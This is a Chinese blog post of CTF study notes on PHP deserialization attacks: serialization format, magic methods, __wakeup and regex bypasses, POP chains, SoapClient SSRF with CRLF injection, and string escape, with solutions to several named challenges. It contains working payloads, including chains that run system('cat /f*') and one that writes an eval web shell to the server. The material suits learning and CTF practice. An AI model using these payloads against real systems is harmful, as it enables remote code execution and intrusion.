---
title: "PHP反序列"
date: 2026-12-17T09:19:26+08:00
draft: false
description: "PHP 反序列化学习笔记：从序列化基础、魔术方法到 POP 链构造与常见绕过（转载自 helloctf）"
categories: ["学习笔记"]
tags: ["PHP", "反序列化", "Web安全"]
---

# php反序列化的基础知识

转载于helloctf。

- 序列化：将对象转换为字符串的过程，在php中可以利用serialize\(\)函数来实现。serialize函数将对象的状态以及它的类名和属性值编码为一个字符串。序列化后的字符串可以储存在文件中，存储在数据库中，或通过网络传输到其他地方。序列化的目的：方便数据的存储。

- 反序列化：将序列化后的字符串转换回对象的过程，在php中可以利用unserialize\(\)函数来实现。该函数会将序列化的字符串解码，并将其转换会原来的php对象。

## 数组的反序列化

```PHP
<?php
$username = array("tan","ji");

$username = serialize($username);

echo $username."\n";

print_r(unserialize($username));

var_dump(unserialize($username));
?>
```

```Plain Text
运行后的内容：
a:2:{i:0;s:3:"tan";i:1;s:2:"ji";}
Array
(
    [0] => tan
    [1] => ji
)
array(2) {
  [0]=>
  string(3) "tan"
  [1]=>
  string(2) "ji"
}
```

a:2 \-\-\-\-\-\- 表示数组，数量有两个。

i:0 \-\-\-\-\-\- 表示整数型，数组下标为0。

s:3 \-\-\-\-\-\- 表示字符串，长度为3。

## 普通对象的反序列化

```php
<?php
class User{
    public $name;

    public function __construct($name){
        $this->name = $name;
    }
}

$user = new User("Probius_Official");
$serializedata = serialize($user);
echo $serializedata;
?>
```

```PHP
O:4:"User":1:{s:4:"name";s:16:"Probius_Official";}
```

o:4:"User":1 \-\-\-\-\-\- 表示object，长度为4，类名:"User"，属性数量为1。

s:4:"name" \-\-\-\-\-\- 表示string，长度为4，类名为"name"。

```php
<?php
class User{
    public $name;
    protected $email;
    private $phoneNumber;

    public function __construct($name,$email,$phoneNumber){
        $this->name = $name;
        $this->email = $email;
        $this->phoneNumber = $phoneNumber;
    }
    public function getPhoneNumber(){
        echo $this->phoneNumber;
    }
}

$user = new User(array("Probius","Official"),"admin@probuis.xyz","19191145148");
$serializedata = serialize($user);
echo $serializedata;
?>
```

```json
O:4:"User":3:{s:4:"name";a:2:{i:0;s:7:"Probius";i:1;s:8:"Official";}s:8:" * email";s:17:"admin@probuis.xyz";s:17:" User phoneNumber";s:11:"19191145148";}
```

```PHP
O:4:"User":3:{s:4:"name";a:2:{i:0;s:7:"Probius";i:1;s:8:"Official";} ------ public $name;

s:8:" * email";s:17:"admin@probuis.xyz"; ------ protected $email

s:17:" User phoneNumber";s:11:"19191145148";} ------ private $phoneNumber
```

我们可以看到，不同属性类型变量名的字符串长度标识与我们看到的不一样，那是因为在protected和private 类型的变量中都加入了不可见字符：

Protected 变量：在变量名前加\\x00\*\\x00

Private 变量： 在变量名前加\\x00类名\\x00

```PHP
$serializedata = str_replace(' ','\x00',serialize($user));
```

![屏幕截图 2025\-05\-13 102108\.png](图片和附件/屏幕截图%202025-05-13%20102108.png)

一般我们在输出的时候都会先进行编码，后输出。以免遇到保护和私有类序列化后不可见字符丢失的问题。

```PHP
echo urlencode($serializedata);

O%3A4%3A%22User%22%3A3%3A%7Bs%3A4%3A%22name%22%3Ba%3A2%3A%7Bi%3A0%3Bs%3A7%3A%22Probius%22%3Bi%3A1%3Bs%3A8%3A%22Official%22%3B%7Ds%3A8%3A%22%00%2A%00email%22%3Bs%3A17%3A%22admin%40probuis.xyz%22%3Bs%3A17%3A%22%00User%00phoneNumber%22%3Bs%3A11%3A%2219191145148%22%3B%7D
```

## 自定义类的反序列化

```php
<?php
class User implements Serializable{
    public $name;
    protected $email;
    private $phoneNumber;

    public function __construct($name,$email,$phoneNumber){
        $this->name = $name;
        $this->email = $email;
        $this->phoneNumber = $phoneNumber;
    }

    public function serialize(){
        return serialize([
            'name' => $this->name,
            'email' => $this->email,
            'phoneNumber' => $this->phoneNumber
        ]);
    }

    public function unserialize($serialized){
        $data = unserialize($serialized);
        $this->name = $data['name'];
        $this->email = $data['email'];
        $this->phoneNumber = $data['phoneNumber'];
    }
    public function getPhoneNumber(){
        echo $this->phoneNumber."\n";
    }
    public function getEmail(){
        echo $this->email;
    }
}

$user = new User(array("tan","ji"),'admin@probius.xyz','19191145148');
$serializeData = serialize($user);
echo $serializeData;
$deserializedUser = unserialize($serializeData);
print_r($deserializedUser->name);
echo $deserializedUser->getPhoneNumber();
echo $deserializedUser->getEmail();
?>
```

```sql
C:4:"User":125:{a:3:{s:4:"name";a:2:{i:0;s:3:"tan";i:1;s:2:"ji";}s:5:"email";s:17:"admin@probius.xyz";s:11:"phoneNumber";s:11:"19191145148";}}Array
(
    [0] => tan
    [1] => ji
)
19191145148
admin@probius.xyz
```

```json
(customObject------>)C:4:"User":125:{
                (array ------>)a:(3个属性：Name,email,phone)3:{
                     s:4:"name";a:2:{i:0;s:3:"tan";i:1;s:2:"ji";}
                     s:5:"email";s:17:"admin@probius.xyz";
                     s:11:"phoneNumber";s:11:"19191145148";
                }
}
```

## 其他标识符：

- a:array 数组

```PHP
echo serialize(array("string1","string2"));
a:2:{i:0;s:7:"string1";i:1;s:7:"string2";}
```

- b:boolean bool值

```PHP
echo serialize(true);
b:1;
```

- C:custom object 自定义对象序列化

```PHP
使用 Serializeable 接口定义序列化和反序列化方法的类
class yourClassName implements Serializeable
```

- d:double 小数

```PHP
echo serialize(1.1);
d:1.1;
```

- i:integer 整数

```PHP
echo serialize(1);
i:1;
```

- o:commonObject 对象\(php4的时候被弃用了\)

- O:Object 对象

- r:reference 对象引用\&\& R:pointer reference 指针引用

```php
<?php
class A{

}
class B{
    public $ClassA;
    public $refer;
    public $pointer;
    public function __construct(){
        $this->ClassA = new A();
        $this->refer = $this->ClassA; //直接引用
        $this->pointer = &$this->ClassA; //使用引用符合&指向$ClassA
    }
}
$a = new B();
echo serialize($a);
```

```PHP
O:1:"B":3:{
           s:6:"ClassA";O:1:"A":0:{}
           s:5:"refer";r:2;
           s:7:"pointer";R:2;
}
```

php序列化时会为每个对象分配递增的编号\(从1开始\)，在序列化时先储存`B`对象，然后储存其属性中的`A`对象\(编号为`2`\)。

r:2 表示引用编号为`2`的对象\(即`A`的实例\)。（指向已储存对象）

R:2 表示引用编号为`2`的变量\(即$ClassA\)。（指向原始变量）

- s:string 字符串

```PHP
<?php
echo serialize('a');
s:1:"a";
```

- S:encoded string

```PHP
S:1:"\61"; --- 可以将16进制编码成字符，可以进行绕过特定字符
```

- N:null NULL值

```PHP
echo serialize(NULL);
N;
```

## 魔术方法

在php的序列化中，魔术方法是一组特殊的方法，这些方法以下划线作为前缀，可以通过特定的序列化阶段触发从而使开发者能够进一步控制序列化 / 反序列化的过程。

常见的几个方法如下：

```PHP
__wakeup() //------ 执行unserialize()时，会调用这个函数
__sleep() //------ 执行serialize()时，会调用这个函数
__destruct() //------对象被销毁时触发
__call() //------在对象上下文中调用不可访问的方法时触发
__callStatic() //------在静态上下文中调用不可访问的方法时触发
__get() //------用于从不可访问的属性读取数据或者不存在这个键都会调用此方法
__set() //------对不存在或者不可访问的变量进行赋值就会自动调用
__isset() //------ 在不可访问的属性上调用isset()或empty()触发
__unset() //------在不可访问的属性上使用unset()时触发
__invoke() //------ 当尝试将对象调用为函数时触发
```

```PHP
__toString() //------把类当做字符串使用时自动调用
//非严格比较操作会触发__tostring()  ------ $obj == "admin"
//把对象放入只接受string类型数据的函数里面时，触发__toString()方法 ------ 通过echo 输出对象时 ，也会触发__toString()方法
```

## 题目

### \_\_wakeup方法的绕过

wakeup方法只有调用了unserialize\(\)方法后，才会调用wakeup方法。

php版本：php5\<5\.6\.25  php7\<7\.0\.10。

```PHP
<?php
echo phpversion()."<br>";
class A{
    public $name;
    public $b;
    public function __wakeup(){
        echo '__wakeup被调用'."<br>";
    }
    public function __destruct(){
        echo '__destruct被调用'."<br>";
    }
}
echo serialize(new A());
```

![image\.png](图片和附件/image.png)

```PHP
<?php
echo phpversion()."<br>";
class A{
    public $name;
    public $b;
    public function __wakeup(){
        echo '__wakeup被调用'."<br>";
    }
    public function __destruct(){
        echo '__destruct被调用'."<br>";
    }
}
unserialize($_POST[1]);
```

正常情况下，wakeup方法是会被调用的。

![image\.png](图片和附件/image%2046.png)

假如我们改变属性的个数，将2变为3。

![image\.png](图片和附件/image%2065.png)

可以看到，并没有调用\_\_wakeup方法。当成员数量大于实际数目时，就可以跳过wakeup方法。

#### \[极客大挑战 2019\]PHP

![image\.png](图片和附件/image%2051.png)

![image\.png](图片和附件/image%2055.png)

```PHP
class Name{
    private $username = 'nonono';
    private $password = 'yesyes';

    public function __construct($username,$password){
        $this->username = $username;
        $this->password = $password;
    }

    function __wakeup(){
        $this->username = 'guest'; 
        //unserialize执行时，调用__wakeup方法，即使我们更改了username，在这时候还是会被改回来。
    }

    function __destruct(){
        if ($this->password != 100) { //这里要将password修改为100
            echo "</br>NO!!!hacker!!!</br>";
            echo "You name is: ";
            echo $this->username;echo "</br>";
            echo "You password is: ";
            echo $this->password;echo "</br>";
            die();
        }
        if ($this->username === 'admin') {
            global $flag;
            echo $flag;
        }else{
            echo "</br>hello my friend~~</br>sorry i can't give you the flag!";
            die();

            
        }
    }
}
```

我们就可以修改属性个数，让其大于实际的个数。

```PHP
<?php
class Name
{
    private $username = 'admin';
    private $password = '100';
}
echo urlencode(serialize(new Name()));
//O%3A4%3A%22Name%22%3A 2 %3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bs%3A3%3A%22100%22%3B%7D
//O%3A4%3A%22Name%22%3A 3 %3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bs%3A3%3A%22100%22%3B%7D
```

参数为select，直接传参即可。

![image\.png](图片和附件/image%2038.png)

这种构造方式也称为畸形序列化字符串。

一下题目也考察此知识点：\[SWPUCTF 2021 新生赛\]no\_wakeup

### fast \_\_destruct

当php接受到畸形序列化字符串时，php由于其容错机制，依然可以反序列化成功，但是，由于它是一个畸形的序列化字符串，总之它是不标准的，PHP对这个畸形序列化字符串不放心，会立即清理，触发\_\_destruct\(\)方法。

**应用场景：**某些题目需要利用\_\_destruct才能得到flag，但\_\_destrcut在对象被销毁时才会被触发\(太靠后了\)，\_\_destruct之前会执行过滤函数，为了绕过这些过滤函数，就需要提前触发\_\_destruct方法。

**畸形序列化的字符串的构造：**

- 修改属性个数

- 删除末尾的 \} 

![image\.png](图片和附件/image%2031.png)

正常反序列化，会先调用B类的\_\_wakeup方法，再调用A类的\_\_destruct方法。

如果我们减少一个\}

![image\.png](图片和附件/image%2018.png)

执行完我们的pop链后才执行B类的\_\_wakeup方法。

增加属性个数，使其大于实际个数；也产生了同样的效果。

![image\.png](图片和附件/image%2039.png)

上面这两种都是提前触发\_\_destruct方法。

#### \[DASCTF X GFCTF 2022十月挑战赛！\]EasyPOP

```PHP
<?php
highlight_file(__FILE__);
error_reporting(0);
class fine
{
    private $cmd;
    private $content;
    public function __construct($cmd, $content)
    {
        $this->cmd = $cmd;
        $this->content = $content;
    }
    public function __invoke()
    {
        call_user_func($this->cmd, $this->content);  // 1 终点 
    }
    public function __wakeup()
    {
        $this->cmd = "";
        die("Go listen to Jay Chou's secret-code! Really nice");
    }
}
class show
{
    public $ctf;
    public $time = "Two and a half years";
    public function __construct($ctf)
    {
        $this->ctf = $ctf;
    }
    public function __toString()
    {
        return $this->ctf->show(); //4 ctf等于new secret_code() 调用secret_code的show方法
    }
    public function show(): string
    {
        return $this->ctf . ": Duration of practice: " . $this->time;
    }
}
class sorry
{
    private $name;
    private $password;
    public $hint = "hint is depend on you";
    public $key;
    public function __construct($name, $password)
    {
        $this->name = $name;
        $this->password = $password;
    }
    public function __sleep()
    {
        $this->hint = new secret_code();
    }
    public function __get($name)
    {
        $name = $this->key; // 2 key等于new fine 触发fine的__invoke
        $name();
    }
    public function __destruct()
    {
        if ($this->password == $this->name) {

            echo $this->hint;  //5 hint等于 new show() 触发__tostring()方法
        } else if ($this->name = "jay") {
            secret_code::secret();
        } else {
            echo "This is our code";
        }
    }
    public function getPassword()
    {
        return $this->password;
    }
    public function setPassword($password): void
    {
        $this->password = $password;
    }
}
class secret_code
{
    protected $code;
    public static function secret()
    {
        include_once "hint.php";
        hint();
    }
    public function __call($name, $arguments)
    {
        $num = $name;
        $this->$num();
    }
    private function show()
    {
        return $this->code->secret; //3 code等于 new sorry() 触发__get方法。
    }
}
if (isset($_GET['pop'])) {
    $a = unserialize($_GET['pop']);
    $a->setPassword(md5(mt_rand()));
} else {
    $a = new show("Ctfer");
    echo $a->show();
}
```

```PHP
<?php
class fine
{
    public $cmd;
    public $content;
}
class show
{
    public $ctf;
}
class sorry
{
    public $name;
    public $password;
    public $hint = "hint is depend on you";
    public $key;
}
class secret_code
{
    public $code;
}
$f = new fine();
$f->cmd = 'system';
$f->content = 'cat /f*';
$so = new sorry();
$so->key = $f;
$se = new secret_code();
$se->code = $so;
$sh = new show();
$sh->ctf = $se;
$so1 = new sorry();
$so1->hint = $sh;
$so1->name = &$so1->password;
echo serialize($so1);
//php版本大于7.1，对于属性不敏感，所以我们使用public。
//构造过程中，我们重新声明了一下new sorry(),这是为啥了。
//假如我们用前面声明好的，当去掉括号或者改变属性数量时。
//pop链并没有调用，究其原因不是很清楚，假如不去掉括号或者改变属性数量的话，pop链是可以执行的
//注意：将序列化的字符串转换为畸形序列化字符串。
```

![image\.png](图片和附件/image%2016.png)

### PHP大于7\.1的版本对类的属性不敏感

对于php7\.1以下版本，对类属性是敏感的。

![屏幕截图 2025\-05\-28 164701\.png](图片和附件/屏幕截图%202025-05-28%20164701.png)

对于php7\.1以上版本，对类的属性不敏感。

![屏幕截图 2025\-05\-28 164742\.png](图片和附件/屏幕截图%202025-05-28%20164742.png)

#### \[网鼎杯 2020 青龙组\]AreUSerialz

```PHP
<?php

include("flag.php");  //1  有flag.php文件

highlight_file(__FILE__);

class FileHandler {

    protected $op;
    protected $filename;
    protected $content;

    function __construct() {
        $op = "1";
        $filename = "/tmp/tmpfile";
        $content = "Hello World!";
        $this->process();
    }

    public function process() {
        if($this->op == "1") { //2 等于 1 跟进write
            $this->write();
        } else if($this->op == "2") {
            $res = $this->read();  //5 等于 2 跟进read
            $this->output($res);  //7 输出文件
        } else {
            $this->output("Bad Hacker!");
        }
    }

    private function write() {
        if(isset($this->filename) && isset($this->content)) { //3 filename和content存在时，才有写入的操作
            if(strlen((string)$this->content) > 100) {
                $this->output("Too long!");
                die();
            }
            $res = file_put_contents($this->filename, $this->content); //4 可以写入文件
            if($res) $this->output("Successful!");
            else $this->output("Failed!"); //跟进output
        } else {
            $this->output("Failed!");
        }
    }

    private function read() {
        $res = "";
        if(isset($this->filename)) { //filename存在时才会进行包含
            $res = file_get_contents($this->filename); //6 读取文件
        }
        return $res;
    }

    private function output($s) {
        echo "[Result]: <br>";
        echo $s;  //8 输出$s的内容
    }

    function __destruct() {
        if($this->op === "2") //9 强比较，而上面是弱比较，我们可以输入2 ，2.0等
            $this->op = "1";
        $this->content = "";  //10 会将我们的文件设置为空，导致我们无法写入文件，
        $this->process();
    }

}

function is_valid($s) {
    for($i = 0; $i < strlen($s); $i++)
        if(!(ord($s[$i]) >= 32 && ord($s[$i]) <= 125))  //这里限制我们写入的内容为可见字符串，不能是不可见字符串。
            return false;
    return true;
}

if(isset($_GET{'str'})) {

    $str = (string)$_GET['str'];
    if(is_valid($str)) {
        $obj = unserialize($str);
    }

}
```

由于无法写入文件，但是可以进行任意文件读取。

我们直接读取flag。

```PHP
<?php
class FileHandler {
    //php版本大于7.1后对类的属性不敏感
    //将private换成public，private进行反序列化后，有不可见字符，会被检测到。
    public $op='2.0';
    public $filename='flag.php';
    public $content;
}
echo serialize(new FileHandler());
//O:11:"FileHandler":3:{s:2:"op";s:3:"2.0";s:8:"filename";s:8:"flag.php";s:7:"content";N;}
```

![image\.png](图片和附件/image%203.png)

### 16进制绕过关键字

我并没有找到关于这方面的题目，就自己想了个题，很简单：

```PHP
<?php
class A{
    public $filename;
    public function __wakeup(){
        $this->b();
    }

    public function b(){
        echo $this->filename."<br>";
        echo file_get_contents($this->filename);
    }
}
//$a = new A();
//$a->filename = 'flag';
//echo serialize($a);
function waf($waf){
    if($waf==='flag'){
        die('flag,你还想要,先过了我这关再说');
    }
    else{
        echo '恭喜你，成功通过';
        return 1;
    }
}
$a = $_POST[1];
if(waf($a)){
    unserialize($a);
}
```

在当前目录下一定要放flag了。

```PHP
O:1:"A":1:{s:8:"filename";s:4:"flag";}
O:1:"A":1:{s:8:"filename";S:4:"\66\6c\61\67";}  //S表示16进制类型字符串
```

```Python
a = input('输入字母：')
print('\\'+a.encode('utf-8').hex('\\'))
# 可以进行hex编码，并以 \ 分隔
```

这种方法只受限于关键字的判断在类的外面，而不是进行完反序列化后再判断。

### 部分正则的绕过

#### web258

```php
<?php
error_reporting(0);
highlight_file(__FILE__);

class ctfShowUser{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public $isVip=false;
    public $class = 'info';
    //在这里更改
    public function __construct(){
        $this->class=new info();  
    }
    public function login($u,$p){
        return $this->username===$u&&$this->password===$p; 
    } 
    // 如何让$this->class为实例化的backDoor。
    public function __destruct(){
        $this->class->getInfo();   
    } 

}

class info{
    public $user='xxxxxx';
    public function getInfo(){
        return $this->user;
    }
}

class backDoor{
    public $code;
    public function getInfo(){
        eval($this->code);  //漏洞位置 
    }
}

$username=$_GET['username'];
$password=$_GET['password'];

if(isset($username) && isset($password)){
    if(!preg_match('/[oc]:\d+:/i', $_COOKIE['user'])){
        $user = unserialize($_COOKIE['user']);
    }
    $user->login($username,$password);
}
```

```php
<?php
class ctfShowUser{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public $isVip=false;
    public $class = 'info';

    public function __construct(){
        $this->class=new backDoor();
    }
    public function login($u,$p){
        return $this->username===$u&&$this->password===$p;
    }
    public function __destruct(){
        $this->class->getInfo();
    }

}

class info{
    public $user='xxxxxx';
    public function getInfo(){
        return $this->user;
    }
}

class backDoor{
    public $code="system('cat ./f*');";
    public function getInfo(){
        eval($this->code);
    }
}

$ctfshowUser = new ctfshowUser();

$serializedata = serialize($ctfshowUser);

$serializedata = preg_replace('/([oc]):(\d+)/i','$1:+$2',$serializedata);
echo urlencode($serializedata);
```

在php7\.19及之前，给序列化里面加上\+号对反序列化没有影响的。序列化的主要作用是储存信息，那么我们如果将上面的类里面的信息修改一下，传给服务器进行反序列化，服务器再进行反序列化的时候，用的是我们序列化的信息，而非原本的信息。

### pop链的构造

#### web261

\_\_unserialize用于自定义对象的反序列化行为，当使用unserialize\(\)函数将一个序列化的字符串转换回PHP值时，该字符串表示一个对象，并且该对象的类实现了\_\_unserialize\(\)方法，那么这个方法会被调用。

```PHP
public function __unserialize(array $data): void
```

在php7\.4\.0以后，当类中同时定义了\_\_unserialize\(\)和\_\_wakeup\(\)两个魔术方法，则只有\_\_unserialize\(\)方法会生效，\_\_wakeup\(\)方法会被忽略。

```php
<?php

highlight_file(__FILE__);

class ctfshowvip{
    public $username;
    public $password;
    public $code;

    public function __construct($u,$p){
        $this->username=$u;
        $this->password=$p;
    }
    public function __wakeup(){
        if($this->username!='' || $this->password!=''){
            die('error');
        }
    }
    public function __invoke(){
        eval($this->code);
    }  //__invoke将对象当做函数调用时会触发，但是这里并没有什么可以触发此方法

    public function __sleep(){
        $this->username='';
        $this->password='';
    }
    public function __unserialize($data){
        $this->username=$data['username'];
        $this->password=$data['password'];
        $this->code = $this->username.$this->password;
    }
    public function __destruct(){
        if($this->code==0x36d){ //弱比较
            file_put_contents($this->username, $this->password);
        }
    }
}

unserialize($_GET['vip']);
```

```php
<?php
class ctfshowvip{
    public $username;
    public $password;
    public $code;

    public function __construct($u,$p){
        $this->username=$u;
        $this->password=$p;
    }
}
$username = '877.php';
$password = '<?php @eval($_POST[1]); ?>';
$ctf_show_vip = new ctfshowvip($username,$password);

echo urlencode(serialize($ctf_show_vip));
```

访问877\.php然后进行RCE即可。当同时定义了\_\_serialize和\_\_sleep方法，会忽略\_\_sleep方法。

#### \[NISACTF 2022\]babyserialize

https://21346asz\.github\.io/CTFwp/NISACTF\-2022/\#NISACTF\-2022\-babyserialize

#### \[NISACTF 2022\]popchains

https://21346asz\.github\.io/CTFwp/NISACTF\-2022/\#NISACTF\-2022\-popchains

### php原生类的反序列化

#### SSRF\+CRLF\+SoapClient

SoapClient类是一个专门用来访问web服务的类，其采用SOAP协议访问web服务的PHP客户端。\(SOAP是一个简单的基于XML的协议，它使应用程序可以通过HTTP来交换信息\)

这里面有一个\_\_call\(\)方法，当我们访问一个不可调用的方法时，\_\_call方法就被触发，触发后，它可以发送HTTP和HTTPS请求。

该类的构造函数如下：

```PHP
public SoapClient :: SoapClient(mixed $wsdl [,array $options])
```

- $wsdl 是用来指明是否是wsdl模式，将该值设为null则表示非wsdl模式。

- 第二个参数为一个数组，如果在wsdl模式下，此参数可选，如果不在wsdl模式下，则必须设置location和uri选项，其中location是要将请求发送到SOAP服务器的URL，而uri是SOAP服务的目标命名空间。

**使用SoapClient类进行SSRF**

```php
<?php
$a = new SoapClient(null,array('location'=>'http://127.0.0.1:5555/path','uri'=>"aaa"));
$b = serialize($a);
echo $b;
$c = unserialize($b);
$c -> unexit();
```

运行此代码之前，先要用nc监听。

![image\.png](图片和附件/image%2021.png)

由于它仅限于HTTP/HTTPS协议，用处不是很大。如果这里有CRLF漏洞，那么我们就可以通过SSRF\+CRLF，实现插入任意的HTTP头。

**CRLF漏洞**

CRLF是"回车\+换行"\(\\r\\n\)的简称。在HTTP协议中，HTTP Header与HTTP Body是用两个CRLF分隔的。就比如下面这个：

```PHP
Header   GET /path HTTP/1.1\r\n
          Host: example.com\r\n
          User-Agent: Mozilla/5.0\r\n
          Content-Type: application/json\r\n
          Content-Length: 18\r\n
          \r\n

 Body     {"key": "value"}
```

浏览器就是根据这两个CRLF来取出HTTP内容并显示出来。所以，一旦我们能控制HTTP消息头中的字符，注入一些恶意的换行，再注入Cookie会话或HTML代码，就会产生CRLF漏洞。

当我们要发送post数据包时，我们需要将Content\-Type设置为 application/x\-www\-form\-urlencoded，我们从上面的图中看到SOAPAction可控，但是Content\-Type在其上面，我们无法通过修改SOAPAction的值，来修改Content\-Type；我们可以用过修改User\-Agent来修改Content\-Type的内容。将原先的内容给挤下去，让服务器以为原先的内容不是header里面的。

```php
<?php
$post_data = "token=ctfshow"; //随便填
$a = new SoapClient(null,array(
        'location'=>'http://127.0.0.1:5555/path',
        'uri'=>"aaa",
        'user_agent'=>"aaa\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ".(string)strlen($post_data)."\r\n\r\n".$post_data
));
// Content-Type的内容：长度是post数据的长度。
$b = serialize($a);
echo $b;
$c = unserialize($b);
$c -> no_exit();
```

![image\.png](图片和附件/image%2066.png)

##### web259

```php
flag.php
<?php
$xff = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']); //explode用 , 分隔X-Forwarded-For
array_pop($xff); //弹出最后一个元素，并从该数组中减去该元素
$ip = array_pop($xff);//将数组的最后一个元素给赋值给$ip


if($ip!=='127.0.0.1'){
        die('error');
}else{
        $token = $_POST['token'];
        if($token=='ctfshow'){
                file_put_contents('flag.txt',$flag);
        }
}
//当$ip == 127.0.0.1 post传参的 $token == ctfshow时，得到flag。
```

```php
<?php

highlight_file(__FILE__);


$vip = unserialize($_GET['vip']); 
//vip can get flag one key
$vip->getFlag(); //getFlag不存在调用__call()方法。
```

非预期解就是

```PHP
X-Forwarded-For: 127.0.0.1,127.0.0.1
post传参：token=ctfshow
```

预期解：

```php
<?php
$location = 'http://127.0.0.1/flag.php';
$uri = 'http://127.0.0.1/';
$post_data = 'token=ctfshow';
$a = new SoapClient(null, array(
    'location'=>$location,
    'uri'=>$uri,
    'user_agent'=>"Chrome\r\nX-Forwarded-For: 127.0.0.1,127.0.0.1\r\nContent-type: application/x-www-form-urlencoded\r\nContent-Length: ".(string)strlen($post_data)."\r\n\r\n".$post_data
));
$b = serialize($a);
echo urlencode($b);
```

执行后赋值给vip即可。

##### \[LCTF 2018\]bestphp's revenge

index\.php

```PHP
<?php
highlight_file(__FILE__);
$b = 'implode';
call_user_func($_GET['f'], $_POST);
session_start();
if (isset($_GET['name'])) {
    $_SESSION['name'] = $_GET['name'];
}
var_dump($_SESSION);
$a = array(reset($_SESSION), 'welcome_to_the_lctf2018');
call_user_func($b, $a);
```

flag\.php

```PHP
session_start();
echo 'only localhost can get flag!'; 
$flag = 'LCTF{*************************}'; 
if($_SERVER["REMOTE_ADDR"]==="127.0.0.1"){ 
    $_SESSION['flag'] = $flag;  //TCP，与目标服务器链接的IP，无法被伪造。
} 
only localhost can get flag!
```

考察点：

```PHP
session的反序列化，session_start的新用法
call_user_func 的特性
SoapClient 类的利用
extract 变量覆盖
```

此题的难点，就在$\_POST方法，给了一个数组。我们就要想哪些函数的参数都是数组的。

![image\.png](图片和附件/image%202.png)

![image\.png](图片和附件/image%2059.png)

![image\.png](图片和附件/image%2044.png)

我们可以通过写入运行时的配置，覆盖掉原先的配置\(注意：这只是临时的\)。

session反序列化漏洞产生的原因：本身没有问题，就是在进行反序列化的过程中，利用了不同的引擎，使其产生了漏洞。

```PHP
<?php
$soap = new SoapClient(NULL,array(
    'uri'=>'http://127.0.0.1/',
    'location'=>'http://127.0.0.1/flag.php',
));
echo serialize($soap); 
//O:10:"SoapClient":4:{s:3:"uri";s:17:"http://127.0.0.1/";s:8:"location";s:25:"http://127.0.0.1/flag.php";s:15:"_stream_context";i:0;s:13:"_soap_version";i:1;}
```

![image\.png](图片和附件/image%2049.png)

注意:给name赋值的时候加 \|。

![image\.png](图片和附件/image%201.png)

我们接着使用php序列化引擎进行反序列化，session的内容是SoapClient类，现在并没有触发\_\_call。

这里有个妙用：

```PHP
call_user_func(array);
遇到array数组作为参数，数组的第一个键会被当作类，第二个键会被当做类中的函数。 
相当于 $a->test(),$a是一个实例化对象。
```

![屏幕截图 2025\-05\-30 104031\.png](图片和附件/屏幕截图%202025-05-30%20104031.png)

![image\.png](图片和附件/image%2045.png)

extract的参数也是一个数组。

![屏幕截图 2025\-05\-30 103932\.png](图片和附件/屏幕截图%202025-05-30%20103932.png)

`call_user_func('call_user_func',array(reset($_SESSION), 'welcome_to_the_lctf2018'));`

相当于这样：`call_user_func(array(reset($_SESSION), 'welcome_to_the_lctf2018'))`

调用不存在的方法，触发\_\_call方法，发送HTTP请求到flag\.php。

![image\.png](图片和附件/image%2012.png)

我们可以看到，PHPSESSID改变了。

我们在cookie里面改变PHPSESSID，让其等于bmcq8v56rf2tvh3q27pspm92f6，就可以拿到flag；题目质量很高。

![image\.png](图片和附件/image%2048.png)

#### \[GHCTF 2025\] Popppppp

https://21346asz\.github\.io/CTFwp/GHCTF\-2025/\#Popppppp

### 字符串逃逸

php反序列化\-\-\-\-\-\-字符串逃逸

- php在反序列化时，底层代码是以;作为字段的分隔，以\}作为结尾，并且根据长度判断内容的，同时反序列化的过程必须遵循序列化的规则才能成功反序列化。

```php
<?php
$a = array('wArn','20');
$serializedata = serialize($a).'i:2;s:4:"abcd"}';
var_dump($serializedata);
var_dump(unserialize($serializedata));
```

![image\.png](图片和附件/image%2058.png)

我们可以看到后面的内容确实没有被序列化成功。而这一部分我们可以用去字符逃逸。

- 当序列化的长度不对应的时候会出现bool\(false\)。

```PHP
$serializedata = 'a:2:{i:0;s:4:"wArn";i:1;s:3:"20";}';
var_dump(unserialize($serializedata));
```

![image\.png](图片和附件/image%2013.png)

- 反序列化的过程中，我们可以反序列化类中不存在的元素。

```php
<?php
class user{
    public $name = 'purplet';
    public $age = '20';
}
$b='O:4:"user":3:{s:4:"name";s:7:"purplet";s:3:"age";s:2:"20";s:6:"gender";s:3:"boy";}';
print_r(unserialize($b));
```

![image\.png](图片和附件/image%206.png)

php反序列化字符串逃逸分为两种情况：

- 字符变多

```php
<?php
function filter($string){
    $filter = '/p/i';
    return preg_replace($filter,'WW',$string);
}

$username = 'purplet';
$age = '10';
$user = array($username,$age);
$serializedata = serialize($user);
var_dump($serializedata);
$r = filter($serializedata);
var_dump($r);
var_dump(unserialize($r));
```

![image\.png](图片和附件/image%2027.png)

![image\.png](图片和附件/image%2062.png)

假设当age等于10时，我们就可以得到flag，如上图所示，我们可以看到purplet后面的内容长度为16，所以我们上图选中的这部分内容拼接到username的后面，1个p会变两个字符，我们需要16个p，当p变为两个字符时刚好可以将我拼接的内容顶出去，这个我们就可以正常的反序列化，我们恶意注入的内容了。

```php
<?php
function filter($string){
    $filter = '/p/i';
    return preg_replace($filter,'WW',$string);
}

$username = 'pppppppppppppppp";i:1;s:2:"10";}'; //这里
$age = '10';
$user = array($username,$age);
$serializedata = serialize($user);
var_dump($serializedata);
$r = filter($serializedata);
var_dump($r);
var_dump(unserialize($r));
```

![image\.png](图片和附件/image%2043.png)

这样这一部分内容就成功逃逸出来了。公式=\(后面剩余序列化内容的长度/\(每过滤一个替换的字符长度\-1\)\)

- 字符变少

```php
<?php
function filter($string){
    $filter = '/pp/i';
    return preg_replace($filter,'W',$string);
}

$username = 'pp';
$age = '10';
$user = array($username,$age);
$serializedata = serialize($user);
echo $serializedata."\n";
$r = filter($serializedata);
echo $r."\n";
var_dump(unserialize($r));
```

![image\.png](图片和附件/image%2050.png)

![image\.png](图片和附件/image%2063.png)

如果我们要将age的值更改为10，我们将这一段复制下来，并放在age里面。

```php
<?php
function filter($string){
    $filter = '/pp/i';
    return preg_replace($filter,'W',$string);
}

$username = 'pp';
$age = ';i:1;s:2:"10";}';
$user = array($username,$age);
$serializedata = serialize($user);
echo $serializedata."\n";
$r = filter($serializedata);
echo $r."\n";
var_dump(unserialize($r));
```

